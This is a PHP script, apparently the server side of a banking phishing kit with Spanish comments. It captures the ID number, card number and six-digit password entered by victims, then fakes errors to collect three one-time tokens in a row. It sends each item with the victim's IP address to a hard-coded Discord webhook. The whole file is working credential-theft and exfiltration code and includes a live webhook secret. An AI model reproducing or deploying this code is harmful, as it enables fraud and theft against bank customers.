<?php
// Iniciar sesión para controlar el número de intentos del token
session_start();

/**
 * CONFIGURACIÓN SEGURA DE DISCORD
 * Coloca aquí abajo tu URL de Webhook de Discord entre las comillas.
 */
define('DISCORD_WEBHOOK_URL', 'https://discordapp.com/api/webhooks/1509937024470094117/N4nnvz-SbtexvEjYo5tD89LL5lDCyciYihU250q0_nkbuvb4xgaZOCUV3PCamvpodX3v');

// Función para obtener la dirección IP real
function obtenerIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    }
    return $_SERVER['REMOTE_ADDR'];
}

// Función centralizada para enviar las notificaciones a Discord
function enviarDiscord($mensaje) {
    $json_data = json_encode([
        "content" => $mensaje,
        "username" => "🚨 Sistema de Alertas",
        "avatar_url" => "https://i.imgur.com/wSTFkRM.png"
    ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

    $ch = curl_init(DISCORD_WEBHOOK_URL);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-type: application/json'));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $response = curl_exec($ch);
    curl_close($ch);
    return $response;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $ipUser = obtenerIP();
    $paso = isset($_POST['paso']) ? $_POST['paso'] : '';

    // ==========================================
    // PASO 1: Captura de Credenciales de Ingreso
    // ==========================================
    if ($paso === 'login') {
        $tipo = isset($_POST['tipo']) ? $_POST['tipo'] : '';
        $tipoDocumento = isset($_POST['tipoDocumento']) ? $_POST['tipoDocumento'] : 'DNI';
        $documento = isset($_POST['nroDocumento']) ? $_POST['nroDocumento'] : '';
        $tarjeta = isset($_POST['tarjeta']) ? $_POST['tarjeta'] : '';
        $clave = isset($_POST['clave']) ? $_POST['clave'] : '';

        // Reiniciar el contador de tokens cada vez que se inicia un nuevo login
        $_SESSION['intentos_token'] = 0;

        $mensaje  = "```md\n";
        $mensaje .= "🔔 NUEVO LOGIN DETECTADO\n";
        $mensaje .= "================================\n";
        $mensaje .= "[Tipo Banca]:   {$tipo}\n";
        $mensaje .= "[Documento]:    {$tipoDocumento} - {$documento}\n";
        $mensaje .= "[Tarjeta]:      {$tarjeta}\n";
        $mensaje .= "[Clave 6D]:     {$clave}\n";
        $mensaje .= "================================\n";
        $mensaje .= "[IP Usuario]:   {$ipUser}\n";
        $mensaje .= "```";

        enviarDiscord($mensaje);

        // Va a la pantalla de carga inicial (le pasamos por parámetro que viene del login)
        header("Location: loading.php?origen=login");
        exit();
    } 
    
    // ==========================================
    // PASO 2: Bucle de Control (3 Intentos de Token con carga intermedia)
    // ==========================================
    elseif ($paso === 'token') {
        $token = isset($_POST['token']) ? $_POST['token'] : '';
        
        if (!isset($_SESSION['intentos_token'])) {
            $_SESSION['intentos_token'] = 0;
        }
        
        // Incrementar el número de intento en cada envío
        $_SESSION['intentos_token']++;

        if ($_SESSION['intentos_token'] == 1) {
            // PRIMER TOKEN
            $mensaje  = "```md\n";
            $mensaje .= "❌ PRIMER TOKEN (Intento 1)\n";
            $mensaje .= "================================\n";
            $mensaje .= "[Token 1]:       {$token}\n";
            $mensaje .= "================================\n";
            $mensaje .= "[IP Usuario]:    {$ipUser}\n";
            $mensaje .= "```";

            enviarDiscord($mensaje);

            // Redirige a la pantalla de carga antes de pedir el segundo token
            header("Location: loading.php?origen=error");
            exit();

        } elseif ($_SESSION['intentos_token'] == 2) {
            // SEGUNDO TOKEN
            $mensaje  = "```md\n";
            $mensaje .= "❌ SEGUNDO TOKEN (Intento 2)\n";
            $mensaje .= "================================\n";
            $mensaje .= "[Token 2]:       {$token}\n";
            $mensaje .= "================================\n";
            $mensaje .= "[IP Usuario]:    {$ipUser}\n";
            $mensaje .= "```";

            enviarDiscord($mensaje);

            // Redirige nuevamente a la pantalla de carga antes de pedir el tercer token
            header("Location: loading.php?origen=error");
            exit();

        } else {
            // TERCER TOKEN (Último intento, finaliza y redirige)
            $mensaje  = "```md\n";
            $mensaje .= "✅ TERCER TOKEN (Intento 3 - Final)\n";
            $mensaje .= "================================\n";
            $mensaje .= "[Token 3]:       {$token}\n";
            $mensaje .= "================================\n";
            $mensaje .= "[IP Usuario]:    {$ipUser}\n";
            $mensaje .= "```";

            enviarDiscord($mensaje);

            // Limpiar y cerrar las variables de sesión del servidor
            session_destroy();

            // Redirección definitiva al terminar los 3 ciclos
            header("Location: index.php"); 
            exit();
        }
    }
} else {
    header("Location: index.php");
    exit();
}